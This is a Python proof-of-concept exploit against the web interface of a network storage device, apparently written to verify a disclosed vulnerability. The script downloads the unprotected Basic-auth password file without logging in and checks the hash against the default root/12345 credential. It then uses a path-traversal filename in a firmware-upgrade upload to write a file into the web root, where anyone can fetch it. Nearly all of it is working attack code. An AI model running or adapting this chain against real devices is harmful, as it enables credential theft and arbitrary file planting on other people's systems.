#!/usr/bin/env python3
"""PoC for the PBI 3800D (DXP3800D, firmware 38DR003F / 38PR003E) web interface.

Steps (all against the given base URL, nothing else is contacted):
  1. GET /.passwd            - unauthenticated download of the Apache Basic-auth user file
                               (DocumentRoot = /usr/local/apache/htdocs, only "^\.ht" is denied)
  2. check                   - the DES-crypt hash is compared with the candidate password (default
                               root / 12345, the credential documented in the vendor's upgrade note)
  3. POST /cgi-bin/upgrade.cgi without credentials  -> expected: 401 (Apache Basic auth)
  4. POST /cgi-bin/upgrade.cgi with credentials, multipart filename "../../../usr/local/apache/htdocs/<name>"
                               -> upgrade.cgi builds "/var/ftp/pub/" + name without filtering '/',
                               the body is written outside the upload directory (as user "nobody")
  5. GET /<name>             - the written file is now served by the web server, no credentials

Usage:  poc_web.py http://<device> [--user root] [--password 12345] [--no-write]
Exit code 0 only when every step behaved as described.
"""
import base64, hashlib, http.client, secrets, sys, urllib.parse

args = sys.argv[1:]
base = args[0] if args else None
opts = {'--user': 'root', '--password': '12345'}
write = True
i = 1
while i < len(args):
    if args[i] in opts:
        opts[args[i]] = args[i + 1]; i += 2
    elif args[i] == '--no-write':
        write = False; i += 1
    else:
        sys.exit(__doc__)
if not base:
    sys.exit(__doc__)
u = urllib.parse.urlparse(base)
conn_args = (u.hostname, u.port or 80)


def request(method, path, body=None, headers=None, auth=None):
    c = http.client.HTTPConnection(*conn_args, timeout=15)
    h = {'Host': '192.168.0.1', 'Connection': 'close'}
    h.update(headers or {})
    if auth:
        h['Authorization'] = 'Basic ' + base64.b64encode(auth.encode()).decode()
    c.request(method, path, body=body, headers=h)
    r = c.getresponse()
    data = r.read()
    c.close()
    return r.status, dict(r.getheaders()), data


ok = True


def step(expect, got, text):
    global ok
    good = (got == expect)
    ok &= good
    print('[%s] %s' % ('+' if good else '!', text))


print('target %s' % base)
# 1 + 2 ---------------------------------------------------------------------------------------------
st, hd, data = request('GET', '/.passwd')
print('GET /.passwd -> %d, %d bytes, %s' % (st, len(data), data[:60].decode('latin1').strip()))
step(200, st, 'step 1: Basic-auth user file downloaded without credentials (expected 200)')
try:
    import crypt
    user, pw = data.decode().strip().split(':')[:2]
    match = crypt.crypt(opts['--password'], pw) == pw
    step(True, match, 'step 2: DES-crypt hash %r matches %s/%s' % (pw, opts['--user'], opts['--password']))
except ImportError:
    print('[ ] step 2: python crypt module unavailable, hash not checked')

# 3 -------------------------------------------------------------------------------------------------
name = 'poc_b04_18_%s.html' % secrets.token_hex(4)
marker = 'B04-18-PoC-' + secrets.token_hex(6)
boundary = '----B04-18-PoC-%s' % secrets.token_hex(8)
trav = '../../../usr/local/apache/htdocs/' + name      # /var/ftp/pub/../../../usr/local/apache/htdocs/<name>
body = ('--%s\r\nContent-Disposition: form-data; name="upgrade_file"; filename="%s"\r\n'
        'Content-Type: application/octet-stream\r\n\r\n%s\r\n--%s--\r\n' % (boundary, trav, marker, boundary)).encode()
ctype = {'Content-Type': 'multipart/form-data; boundary=' + boundary}
st, hd, _ = request('POST', '/cgi-bin/upgrade.cgi', body, ctype)
print('POST /cgi-bin/upgrade.cgi (traversal filename, no credentials) -> %d %s' % (st, hd.get('WWW-Authenticate', '')))
step(401, st, 'step 3: without credentials Apache answers 401 (the CGI is behind Basic auth)')

# 4 + 5 ---------------------------------------------------------------------------------------------
if write:
    st, hd, _ = request('POST', '/cgi-bin/upgrade.cgi', body, ctype, auth='%s:%s' % (opts['--user'], opts['--password']))
    print('POST /cgi-bin/upgrade.cgi (filename="%s", %s:**) -> %d' % (trav, opts['--user'], st))
    step(200, st, 'step 4: with credentials the upload is accepted (expected 200)')
    st, hd, data = request('GET', '/' + name)
    print('GET /%s (no credentials) -> %d, %d bytes, %r' % (name, st, len(data), data.decode('latin1').strip()))
    step(200, st, 'step 5: the traversed file is served from the DocumentRoot (expected 200)')
    step(marker.encode(), data, 'step 5: body is the uploaded marker -> written outside /var/ftp/pub')
print('RESULT: %s' % ('all steps as expected' if ok else 'DEVIATION from the expected behaviour'))
sys.exit(0 if ok else 1)
